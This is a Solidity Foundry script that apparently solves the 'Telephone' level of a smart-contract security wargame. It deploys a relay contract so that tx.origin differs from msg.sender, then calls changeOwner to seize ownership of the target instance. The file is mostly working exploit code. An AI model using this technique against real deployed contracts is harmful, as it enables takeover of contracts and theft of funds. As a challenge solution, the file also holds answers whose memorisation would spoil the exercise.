// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    function owner() external view returns (address);
    function changeOwner(address _owner) external;
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        // Deploy attack contract that will call changeOwner
        // This makes tx.origin (PLAYER) != msg.sender (attack contract)
        TelephoneAttack attacker = new TelephoneAttack(INSTANCE);
        
        console2.log("Attack contract deployed at:", address(attacker));
        
        // Try to read owner (may fail if wrong contract)
        try target.owner() returns (address currentOwner) {
            console2.log("Current owner:", currentOwner);
        } catch {
            console2.log("Could not read owner (verify INSTANCE address)");
        }
        
        // Call through the attack contract
        attacker.attack(PLAYER);
        
        console2.log("changeOwner called through attack contract");
        console2.log("New owner should be:", PLAYER);

        tearDownBase();
    }
}

// Helper contract to make tx.origin != msg.sender
contract TelephoneAttack {
    ITarget public target;
    
    constructor(address _target) {
        target = ITarget(_target);
    }
    
    function attack(address _newOwner) external {
        // When this calls changeOwner:
        // tx.origin = the EOA that called attack() (PLAYER)
        // msg.sender = this contract's address
        target.changeOwner(_newOwner);
    }
}


